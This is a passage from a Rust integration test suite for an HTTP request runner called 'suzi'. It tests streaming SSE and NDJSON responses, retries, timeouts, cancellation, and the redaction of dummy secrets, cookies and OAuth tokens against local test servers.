    assert_eq!(response["stream"]["content_type"], "text/event-stream");
    assert_eq!(response["stream"]["event_count"], 3);
    let events = response["stream"]["events"].as_array().unwrap();
    assert_eq!(events.len(), 3);
    assert_eq!(events[0]["index"], 1);
    assert!(events[0]["data"].as_str().unwrap().contains("***"));
    assert_eq!(events[1]["data"], "line one\nline two");
    assert_eq!(events[2]["data"], "after");
    assert!(events[0]["elapsed_ms"].is_u64());
    assert!(out_stderr.contains("STREAM  stream  event=1  +"));
    assert!(out_stderr.contains("  {\"token\":\"***\"}"));
    assert_eq!(server.requests().len(), 1);
}

#[test]
fn streaming_ndjson_directive_emits_incremental_human_output() {
    let dir = TestDir::new("stream-ndjson");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "application/x-ndjson");
        stream.write_all(b"{\"n\":1}\n").unwrap();
        stream.flush().unwrap();
        thread::sleep(Duration::from_millis(20));
        stream.write_all(b"{\"n\":2} \t\r\n").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "events.http",
        &format!("# @name events\n# @stream\nGET {}/ndjson\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "events.http"]);
    let text = stdout(&out);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(text.starts_with("STREAM  events  event=1  +"), "{text}");
    assert!(text.contains("  {\"n\":1}\n"));
    assert!(text.contains("STREAM  events  event=2  +"));
    assert!(text.contains("  {\"n\":2}\n"));
    assert!(text.contains("Summary: 1 passed, 0 failed, 1 total"));
    assert!(stderr(&out).is_empty());

    let listed = json(&suzi(
        dir.path(),
        &["list", "events.http", "--detailed", "--json"],
    ));
    assert_eq!(listed[0]["stream"], true);
}

#[test]
fn streaming_ndjson_discards_unterminated_trailing_line_at_eof() {
    let dir = TestDir::new("stream-ndjson-eof");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "application/x-ndjson");
        stream.write_all(b"{\"n\":1}\n{\"partial\":true}").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "eof.http",
        &format!("# @name eof\n# @stream\nGET {}/ndjson\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "eof.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let stream = &doc["results"][0]["response"]["stream"];
    assert_eq!(stream["event_count"], 1);
    let events = stream["events"].as_array().unwrap();
    assert_eq!(events.len(), 1);
    assert_eq!(events[0]["data"], "{\"n\":1}");
}

#[test]
fn streaming_capture_suppresses_incremental_events_and_redacts_aggregate() {
    let dir = TestDir::new("stream-capture");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "application/x-ndjson");
        stream.write_all(b"{\"ticket\":\"abc123\"}\n").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "capture.http",
        &format!(
            "# @name captured\n# @stream\n# @capture ticket = jsonpath $.ticket\nGET {}/ndjson\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "capture.http", "--json"]);
    let out_stdout = stdout(&out);
    let out_stderr = stderr(&out);
    assert_eq!(out.status.code(), Some(0), "stderr: {out_stderr}");
    assert!(!out_stdout.contains("abc123"), "{out_stdout}");
    assert!(!out_stderr.contains("abc123"), "{out_stderr}");
    assert!(!out_stderr.contains("STREAM"), "{out_stderr}");
    let doc = json(&out);
    let response = &doc["results"][0]["response"];
    assert_eq!(
        response["stream"]["events"][0]["data"],
        "{\"ticket\":\"***\"}"
    );
    assert_eq!(response["body"], "{\"ticket\":\"***\"}\n");
}

#[test]
fn streaming_early_event_redacts_secret_used_only_by_later_request() {
    let dir = TestDir::new("stream-later-secret");
    let secret = "plainvalue-9876-abc";
    let server = StreamingServer::start(move |req, stream| {
        if req.target == "/stream" {
            write_stream_headers(stream, "application/x-ndjson");
            stream
                .write_all(format!("{{\"echo\":\"{secret}\"}}\n").as_bytes())
                .unwrap();
            stream.flush().unwrap();
        } else {
            let body = "{\"ok\":true}";
            let response = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            stream.write_all(response.as_bytes()).unwrap();
            stream.flush().unwrap();
        }
    });
    dir.write(
        "later-secret.http",
        &format!(
            "# @name live\n# @stream\nGET {}/stream\n###\n# @name uses_secret\nGET {}/echo?t={{{{secret:later_token}}}}\n",
            server.base(),
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "later-secret.http", "--json"],
        &[("SUZI_SECRET_LATER_TOKEN", secret)],
    );
    let out_stdout = stdout(&out);
    let out_stderr = stderr(&out);
    assert_eq!(out.status.code(), Some(0), "stderr: {out_stderr}");
    assert!(!out_stdout.contains(secret), "{out_stdout}");
    assert!(!out_stderr.contains(secret), "{out_stderr}");
    assert!(
        out_stderr.contains("STREAM  live  event=1  +"),
        "{out_stderr}"
    );
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["stream"]["events"][0]["data"],
        "{\"echo\":\"***\"}"
    );
    let requests = server.requests();
    assert_eq!(requests.len(), 2);
    assert!(requests[1].target.contains(&format!("t={secret}")));
}

#[test]
fn streaming_final_event_redacts_secret_when_sink_disabled_and_fail_fast_stops() {
    let dir = TestDir::new("stream-final-later-secret");
    let secret = "plainvalue-4321-xyz";
    let server = StreamingServer::start(move |req, stream| {
        if req.target == "/stream" {
            write_stream_headers(stream, "application/x-ndjson");
            stream
                .write_all(format!("{{\"echo\":\"{secret}\"}}\n").as_bytes())
                .unwrap();
            stream.flush().unwrap();
        } else {
            let body = "{\"ok\":true}";
            let response = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            stream.write_all(response.as_bytes()).unwrap();
            stream.flush().unwrap();
        }
    });
    dir.write(
        "final-later-secret.http",
        &format!(
            "# @name live\n# @stream\n# @assert status == 201\nGET {}/stream\n###\n# @name uses_secret\nGET {}/echo?t={{{{secret:later_token}}}}\n",
            server.base(),
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &[
            "run",
            "final-later-secret.http",
            "--json",
            "--error-json",
            "--fail-fast",
        ],
        &[("SUZI_SECRET_LATER_TOKEN", secret)],
    );
    let out_stdout = stdout(&out);
    let out_stderr = stderr(&out);
    assert_eq!(out.status.code(), Some(1), "stderr: {out_stderr}");
    assert!(!out_stdout.contains(secret), "{out_stdout}");
    assert!(!out_stderr.contains(secret), "{out_stderr}");
    assert!(!out_stderr.contains("STREAM"), "{out_stderr}");
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["stream"]["events"][0]["data"],
        "{\"echo\":\"***\"}"
    );
    assert_eq!(server.requests().len(), 1);
}

#[test]
fn streaming_large_line_split_across_chunks_stays_whole() {
    let dir = TestDir::new("stream-large-line");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "text/event-stream");
        let body = format!("data: {}\n\n", "x".repeat(100_000));
        for piece in body.as_bytes().chunks(4096) {
            stream.write_all(piece).unwrap();
            stream.flush().unwrap();
            thread::sleep(Duration::from_millis(1));
        }
    });
    dir.write(
        "large.http",
        &format!("# @name large\n# @stream\nGET {}/sse\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "large.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let data = doc["results"][0]["response"]["stream"]["events"][0]["data"]
        .as_str()
        .unwrap();
    assert_eq!(data.len(), 100_000);
    assert!(data.bytes().all(|byte| byte == b'x'));
}

#[test]
fn streaming_later_capture_suppresses_incremental_events_for_whole_run() {
    let dir = TestDir::new("stream-capture-later");
    let server = StreamingServer::start(|req, stream| {
        if req.target == "/stream" {
            write_stream_headers(stream, "application/x-ndjson");
            stream.write_all(b"{\"ticket\":\"abc123\"}\n").unwrap();
            stream.flush().unwrap();
        } else {
            let body = r#"{"ticket":"abc123"}"#;
            let response = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            stream.write_all(response.as_bytes()).unwrap();
            stream.flush().unwrap();
        }
    });
    dir.write(
        "later.http",
        &format!(
            "# @name live\n# @stream\nGET {}/stream\n###\n# @name capture\n# @capture ticket = jsonpath $.ticket\nGET {}/cap\n",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "later.http", "--json"]);
    let out_stdout = stdout(&out);
    let out_stderr = stderr(&out);
    assert_eq!(out.status.code(), Some(0), "stderr: {out_stderr}");
    assert!(!out_stdout.contains("abc123"), "{out_stdout}");
    assert!(!out_stderr.contains("abc123"), "{out_stderr}");
    assert!(!out_stderr.contains("STREAM"), "{out_stderr}");
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["stream"]["events"][0]["data"],
        "{\"ticket\":\"***\"}"
    );
}

#[test]
fn streaming_read_error_records_no_fixture() {
    let dir = TestDir::new("stream-record-error");
    let server = StreamingServer::start(|_req, stream| {
        let head = b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n";
        stream.write_all(head).unwrap();
        let body = b"data: first\n\n";
        stream
            .write_all(format!("{:x}\r\n", body.len()).as_bytes())
            .unwrap();
        stream.write_all(body).unwrap();
        stream.write_all(b"\r\n").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "cut.http",
        &format!("# @name cut\n# @stream\nGET {}/sse\n", server.base()),
    );
    let out = suzi(
        dir.path(),
        &["run", "cut.http", "--record", "fixtures", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert!(
        doc["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("failed to read response body"),
        "{}",
        doc["results"][0]["error"]
    );
    let fixture_dir = dir.path().join("fixtures");
    assert!(
        !fixture_dir.exists() || fs::read_dir(&fixture_dir).unwrap().next().is_none(),
        "failed read must not record a fixture"
    );
}

#[test]
fn streaming_required_rejects_other_content_types_but_flag_auto_buffers() {
    let dir = TestDir::new("stream-content-type");
    let server = ThreadedServer::start(|_req| json_response(200, r#"{"ok":true}"#));
    dir.write(
        "required.http",
        &format!("# @name needed\n# @stream\nGET {}/json\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "required.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap();
    assert!(error.contains("streaming requires Content-Type"), "{error}");
    assert!(doc["results"][0]["response"].is_null());

    dir.write(
        "auto.http",
        &format!("# @name auto\nGET {}/json\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "auto.http", "--stream", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["response"]["body"], "{\"ok\":true}");
    assert!(doc["results"][0]["response"].get("stream").is_none());
}

#[test]
fn streaming_timeout_keeps_partial_events_and_does_not_retry() {
    let dir = TestDir::new("stream-timeout");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "text/event-stream");
        stream.write_all(b"data: first\n\n").unwrap();
        stream.flush().unwrap();
        thread::sleep(Duration::from_millis(1300));
        let _ = stream.write_all(b"data: second\n\n");
    });
    dir.write(
        "slow.http",
        &format!(
            "# @name slow\n# @stream\n# @timeout 1\n# @retry 2 delay=1ms\nGET {}/sse\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "slow.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let result = &doc["results"][0];
    assert!(
        result["error"]
            .as_str()
            .unwrap()
            .contains("failed to read response body"),
        "{}",
        result["error"]
    );
    let events = result["response"]["stream"]["events"].as_array().unwrap();
    assert_eq!(events.len(), 1);
    assert_eq!(events[0]["data"], "first");
    assert_eq!(server.requests().len(), 1);
}

#[test]
fn streaming_disconnect_keeps_completed_events_and_reports_read_error() {
    let dir = TestDir::new("stream-disconnect");
    let server = StreamingServer::start(|_req, stream| {
        let head = b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n";
        stream.write_all(head).unwrap();
        let body = b"data: first\n\n";
        stream
            .write_all(format!("{:x}\r\n", body.len()).as_bytes())
            .unwrap();
        stream.write_all(body).unwrap();
        stream.write_all(b"\r\n").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "cut.http",
        &format!("# @name cut\n# @stream\nGET {}/sse\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "cut.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let result = &doc["results"][0];
    assert!(
        result["error"]
            .as_str()
            .unwrap()
            .contains("failed to read response body"),
        "{}",
        result["error"]
    );
    assert_eq!(result["response"]["stream"]["events"][0]["data"], "first");
}

#[test]
fn streaming_cancellation_after_first_event_stops_the_run() {
    use suzi_http::run::{RunFailure, RunOptions, StreamSink};
    let dir = TestDir::new("stream-cancel");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "text/event-stream");
        let _ = stream.write_all(b"data: one\n\ndata: two\n\n");
        let _ = stream.flush();
    });
    let file = dir.write(
        "cancel.http",
        &format!("# @name live\n# @stream\nGET {}/sse\n", server.base()),
    );
    let cancel = Arc::new(AtomicBool::new(false));
    let emitted = Arc::new(AtomicUsize::new(0));
    let cancel_for_sink = Arc::clone(&cancel);
    let emitted_for_sink = Arc::clone(&emitted);
    let mut options = RunOptions::new(dir.path().to_path_buf());
    options.stream_sink = Some(StreamSink::new(move |_event| {
        emitted_for_sink.fetch_add(1, Ordering::SeqCst);
        cancel_for_sink.store(true, Ordering::SeqCst);
    }));
    let display = suzi_http::run::normalize_display_path(&file);
    let cancel_for_run = Arc::clone(&cancel);
    let err =
        suzi_http::run::run_file_groups_with_cancel(vec![(display, file)], &options, move || {
            cancel_for_run.load(Ordering::SeqCst)
        })
        .unwrap_err();
    assert!(
        matches!(&err, RunFailure::Config(msg) if msg == "run cancelled"),
        "{err:?}"
    );
    assert_eq!(emitted.load(Ordering::SeqCst), 1);
}

#[test]
fn streaming_directive_rejects_download_and_malformed_or_duplicate_forms() {
    let dir = TestDir::new("stream-errors");
    let server = ThreadedServer::start(|_req| json_response(200, "{}"));
    dir.write(
        "both.http",
        &format!("# @stream\n# @download out.bin\nGET {}/x\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "both.http"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("cannot combine @stream with @download"),
        "{}",
        stderr(&out)
    );
    assert!(server.requests().is_empty());

    dir.write("bad.http", "# @stream extra\nGET http://127.0.0.1/x\n");
    let out = suzi(dir.path(), &["run", "bad.http"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("malformed @stream directive: expected no arguments"),
        "{}",
        stderr(&out)
    );

    dir.write("dup.http", "# @stream\n# @stream\nGET http://127.0.0.1/x\n");
    let out = suzi(dir.path(), &["run", "dup.http"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("duplicate @stream directive"),
        "{}",
        stderr(&out)
    );

    dir.write(
        "mixed.http",
        &format!(
            "# @name conflict\n# @stream\n# @download out.bin\nGET {}/conflict\n###\n# @name normal\nGET {}/normal\n",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "mixed.http", "--request", "normal"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(
        stderr(&out).contains("cannot combine @stream with @download"),
        "{}",
        stderr(&out)
    );
    assert!(server.requests().is_empty());
}
#[test]
fn streaming_cookie_values_are_redacted_before_incremental_events() {
    let dir = TestDir::new("stream-cookie");
    let cookie_value = "q7z";
    let server = StreamingServer::start(|_req, stream| {
        let head = "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nSet-Cookie: sid=q7z; Path=/\r\nConnection: close\r\n\r\n";
        stream.write_all(head.as_bytes()).unwrap();
        stream.flush().unwrap();
        stream.write_all(b"data: sid=q7z\n\n").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "cookie.http",
        &format!("# @name cookie\nGET {}/sse\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "cookie.http", "--stream", "--json"]);
    let out_stdout = stdout(&out);
    let out_stderr = stderr(&out);
    assert_eq!(out.status.code(), Some(0), "stderr: {out_stderr}");
    assert!(!out_stdout.contains(cookie_value), "{out_stdout}");
    assert!(!out_stderr.contains(cookie_value), "{out_stderr}");
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["stream"]["events"][0]["data"],
        "sid=***"
    );
    assert!(out_stderr.contains("STREAM  cookie  event=1  +"));
    assert!(out_stderr.contains("  sid=***"));
}

#[test]
fn streaming_json_error_json_keeps_stderr_json_only() {
    let dir = TestDir::new("stream-error-json");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "application/x-ndjson");
        stream.write_all(b"{\"n\":1}\n").unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "fail.http",
        &format!(
            "# @name fail\n# @stream\n# @assert status == 201\nGET {}/ndjson\n",
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "fail.http", "--stream", "--json", "--error-json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let out_stderr = stderr(&out);
    assert!(!out_stderr.contains("STREAM"), "{out_stderr}");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes[0]["error"]["code"], "assertion");
    let doc = json(&out);
    assert_eq!(
        doc["results"][0]["response"]["stream"]["events"][0]["data"],
        "{\"n\":1}"
    );
}

#[test]
fn streaming_many_small_lines_preserve_all_events() {
    let dir = TestDir::new("stream-many-lines");
    let server = StreamingServer::start(|_req, stream| {
        write_stream_headers(stream, "application/x-ndjson");
        let mut body = String::new();
        for i in 0..1000 {
            body.push_str(&format!("{{\"n\":{i}}}\n"));
        }
        stream.write_all(body.as_bytes()).unwrap();
        stream.flush().unwrap();
    });
    dir.write(
        "many.http",
        &format!("# @name many\n# @stream\nGET {}/ndjson\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "many.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let stream = &doc["results"][0]["response"]["stream"];
    assert_eq!(stream["event_count"], 1000);
    let events = stream["events"].as_array().unwrap();
    assert_eq!(events.len(), 1000);
    assert_eq!(events[0]["data"], "{\"n\":0}");
    assert_eq!(events[999]["data"], "{\"n\":999}");
}

#[test]
fn retry_statuses_are_retried_and_other_statuses_are_final() {
    let dir = TestDir::new("retry-statuses");
    for status in [429u16, 500, 502, 503, 504] {
        let server = ScriptServer::start(vec![
            script_response(
                status,
                format!(r#"{{"attempt":"intermediate","marker":"intermediate-{status}"}}"#),
            ),
            script_response(200, r#"{"attempt":"final"}"#),
        ]);
        let base = server.base();
        dir.write(
            "retry.http",
            &format!(
                "# @name retry-{status}\n\
# @retry 2 delay=1ms\n\
# @assert status == 200\n\
# @assert jsonpath $.attempt == \"final\"\n\
GET {base}/retry\n"
            ),
        );
        let out = suzi(dir.path(), &["run", "retry.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(0),
            "status {status}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        let result = &doc["results"][0];
        assert_eq!(result["status"], 200, "status {status}: {doc}");
        assert_eq!(result["error"], Value::Null, "status {status}: {doc}");
        let assertions = result["assertions"].as_array().unwrap();
        assert_eq!(assertions.len(), 2, "status {status}: {doc}");
        assert!(
            assertions.iter().all(|a| a["passed"] == true),
            "status {status}: {doc}"
        );
        assert!(
            result["response"]["body"]
                .as_str()
                .unwrap()
                .contains("final"),
            "status {status}: {doc}"
        );
        let text = stdout(&out);
        assert!(
            !text.contains(&format!("intermediate-{status}")),
            "status {status}: {text}"
        );
        let requests = server.requests();
        assert_eq!(requests.len(), 2, "status {status}: {requests:?}");
        assert!(
            requests.iter().all(|r| r.target == "/retry"),
            "status {status}: {requests:?}"
        );
    }

    for status in [400u16, 404, 501] {
        let server = ScriptServer::start(vec![
            script_response(status, format!(r#"{{"marker":"final-{status}"}}"#)),
            script_response(200, r#"{"marker":"should-not-run"}"#),
        ]);
        let base = server.base();
        dir.write(
            "final.http",
            &format!(
                "# @name final-{status}\n\
# @retry 3 delay=1ms\n\
GET {base}/final\n"
            ),
        );
        let out = suzi(dir.path(), &["run", "final.http", "--json"]);
        assert_eq!(
            out.status.code(),
            Some(0),
            "status {status}: stdout {} stderr {}",
            stdout(&out),
            stderr(&out)
        );
        let doc = json(&out);
        assert_eq!(doc["results"][0]["status"], status, "{doc}");
        assert_eq!(doc["results"][0]["error"], Value::Null, "{doc}");
        assert!(
            doc["results"][0]["response"]["body"]
                .as_str()
                .unwrap()
                .contains(&format!("final-{status}")),
            "{doc}"
        );
        let requests = server.requests();
        assert_eq!(requests.len(), 1, "status {status}: {requests:?}");
        assert_eq!(requests[0].target, "/final", "status {status}");
    }

    let server = ScriptServer::start(vec![
        script_response(503, r#"{"ok":false,"marker":"first-503-body"}"#),
        script_response(503, r#"{"ok":true,"marker":"last-503-body"}"#),
    ]);
    let base = server.base();
    dir.write(
        "final-retryable.http",
        &format!(
            "# @name final-retryable\n\
# @retry 2 delay=1ms\n\
# @assert status == 503\n\
# @assert jsonpath $.ok == true\n\
GET {base}/final-503\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "final-retryable.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 503, "{doc}");
    assert_eq!(result["error"], Value::Null, "{doc}");
    let assertions = result["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 2, "{doc}");
    assert!(assertions.iter().all(|a| a["passed"] == true), "{doc}");
    let body = result["response"]["body"].as_str().unwrap();
    assert!(body.contains("last-503-body"), "{body}");
    assert!(!body.contains("first-503-body"), "{body}");
    assert!(!stdout(&out).contains("first-503-body"), "{}", stdout(&out));
    assert_eq!(server.requests().len(), 2);
}

#[test]
fn retry_transport_errors_retry_recover_and_exhaust_with_redaction() {
    let dir = TestDir::new("retry-transport");
    let secret = "retry-secret-9f8e7d";

    let server = ScriptServer::start(vec![
        ScriptReply::Close,
        script_response(200, r#"{"ok":true}"#),
    ]);
    let base = server.base();
    dir.write(
        "recover.http",
        &format!("# @name recover\n# @retry 2 delay=1ms\nGET {base}/recover\n"),
    );
    let out = suzi(dir.path(), &["run", "recover.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(doc["results"][0]["error"], Value::Null, "{doc}");
    assert_eq!(server.requests().len(), 2);
    drop(server);

    let server = ScriptServer::start(vec![
        ScriptReply::Truncated {
            status: 500,
            body: "partial-body-marker".into(),
        },
        script_response(200, r#"{"ok":true}"#),
    ]);
    let base = server.base();
    dir.write(
        "partial.http",
        &format!("# @name partial\n# @retry 2 delay=1ms\nGET {base}/partial\n"),
    );
    let out = suzi(dir.path(), &["run", "partial.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(doc["results"][0]["error"], Value::Null, "{doc}");
    assert!(!stdout(&out).contains("partial-body-marker"));
    assert!(!stderr(&out).contains("partial-body-marker"));
    assert_eq!(server.requests().len(), 2);
    drop(server);

    let server = ScriptServer::start(vec![
        ScriptReply::Close,
        ScriptReply::Close,
        ScriptReply::Close,
    ]);
    let base = server.base();
    dir.write(
        "exhaust.http",
        &format!(
            "# @name exhaust\n\
# @retry 3 delay=1ms\n\
GET {base}/exhaust?token={{{{secret:api_token}}}}\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "exhaust.http", "--json"],
        &[("SUZI_SECRET_API_TOKEN", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    assert!(!text.contains(secret), "{text}");
    assert!(!stderr(&out).contains(secret), "{}", stderr(&out));
    assert!(text.contains("***"), "{text}");
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], Value::Null, "{doc}");
    assert!(
        !result.as_object().unwrap().contains_key("response"),
        "{doc}"
    );
    let err = result["error"].as_str().unwrap();
    assert!(err.contains("after 3 attempts"), "{err}");
    assert!(err.contains("request failed"), "{err}");
    assert!(err.contains("***"), "{err}");
    assert!(!err.contains(secret), "{err}");
    assert!(
        result["url"].as_str().unwrap().contains("token=***"),
        "{doc}"
    );
    assert_eq!(server.requests().len(), 3);
}

#[test]
fn retry_reuses_resolved_request_and_oauth_token_across_attempts() {
    let dir = TestDir::new("retry-oauth");
    let client_secret = "retry-client-secret-2b7c";
    let token = "oauth-retry-token-5d9e";
    let server = ScriptServer::start(vec![
        script_response(
            200,
            format!(r#"{{"access_token":"{token}","token_type":"Bearer"}}"#),
        ),
        script_response(503, r#"{"attempt":"first"}"#),
        script_response(
            200,
            format!(
                r#"{{"attempt":"second","ok":true,"secret":"{client_secret}","token":"{token}"}}"#
            ),
        ),
    ]);
    let base = server.base();
    dir.write(
        "oauth-retry.http",
        &format!(
            "# @name oauth-retry\n\
# @oauth client_credentials {base}/oauth/token client_id=client client_secret={{{{secret:oauth_secret}}}}\n\
# @retry 2 delay=1ms\n\
# @assert status == 200\n\
POST {base}/protected?secret={{{{secret:oauth_secret}}}}&client=client\n\
Content-Type: application/json\n\
X-Client: client\n\
\n\
{{\"secret\":\"{{{{secret:oauth_secret}}}}\"}}\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "oauth-retry.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", client_secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let text = stdout(&out);
    assert!(!text.contains(client_secret), "{text}");
    assert!(!text.contains(token), "{text}");
    assert!(text.contains("secret=***"), "{text}");
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200, "{doc}");
    assert_eq!(result["error"], Value::Null, "{doc}");
    assert_eq!(result["assertions"][0]["passed"], true, "{doc}");
    assert_eq!(
        result["url"],
        format!("{base}/protected?secret=***&client=client"),
        "{doc}"
    );
    assert_eq!(
        result["response"]["body"],
        r#"{"attempt":"second","ok":true,"secret":"***","token":"***"}"#,
        "{doc}"
    );

    let requests = server.requests();
    assert_eq!(requests.len(), 3, "{requests:?}");
    assert_eq!(requests[0].target, "/oauth/token");
    let form = form_pairs(&requests[0].body);
    assert_eq!(
        form.get("grant_type").map(String::as_str),
        Some("client_credentials")
    );
    assert_eq!(form.get("client_id").map(String::as_str), Some("client"));
    assert_eq!(
        form.get("client_secret").map(String::as_str),
        Some(client_secret)
    );
    let expected_target = format!("/protected?secret={client_secret}&client=client");
    let expected_body = format!(r#"{{"secret":"{client_secret}"}}"#);
    let expected_auth = format!("Bearer {token}");
    for req in &requests[1..] {
        assert_eq!(req.method, "POST");
        assert_eq!(req.target, expected_target);
        assert_eq!(req.body, expected_body);
        assert_eq!(
            req.headers.get("authorization").map(String::as_str),
            Some(expected_auth.as_str())
        );
        assert_eq!(
            req.headers.get("x-client").map(String::as_str),
            Some("client")
        );
    }
}

#[test]
fn retry_intermediate_responses_are_not_evaluated_scanned_or_rendered() {
    let dir = TestDir::new("retry-intermediate");
    let intermediate_token = "intermediate-token-zzzz";
    let server = ScriptServer::start(vec![
        script_response(
            503,
            format!(
                r#"{{"access_token":"{intermediate_token}","marker":"intermediate-marker-only"}}"#
            ),
        ),
        script_response(
            200,
            format!(r#"{{"ok":true,"echo":"{intermediate_token}"}}"#),
        ),
    ]);
    let base = server.base();
    dir.write(
        "intermediate.http",
        &format!(
            "# @name first\n\
# @retry 2 delay=1ms\n\
# @assert status == 200\n\
# @assert jsonpath $.ok == true\n\
# @capture tok = jsonpath $.token\n\
GET {base}/first\n\
###\n\
# @name second\n\
GET {base}/second?tok={{{{tok}}}}\n"
        ),
    );
    let out = suzi(dir.path(), &["run", "intermediate.http", "--json"]);
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout {} stderr {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results.len(), 2, "{doc}");
    let first = &results[0];
    assert_eq!(first["status"], 200, "{doc}");
    let assertions = first["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 2, "{doc}");
    assert!(assertions.iter().all(|a| a["passed"] == true), "{doc}");
    let first_err = first["error"].as_str().unwrap();
    assert!(first_err.contains("capture `tok` failed"), "{first_err}");
    assert!(first_err.contains("matched nothing"), "{first_err}");
    let body = first["response"]["body"].as_str().unwrap();
    assert!(
        body.contains(&format!(r#""echo":"{intermediate_token}""#)),
        "intermediate response must not have been scanned for redaction: {body}"
    );
    assert!(!body.contains("intermediate-marker-only"), "{body}");
    let second = &results[1];
    assert_eq!(second["status"], Value::Null, "{doc}");
    assert!(
        !second.as_object().unwrap().contains_key("response"),
        "{doc}"
    );
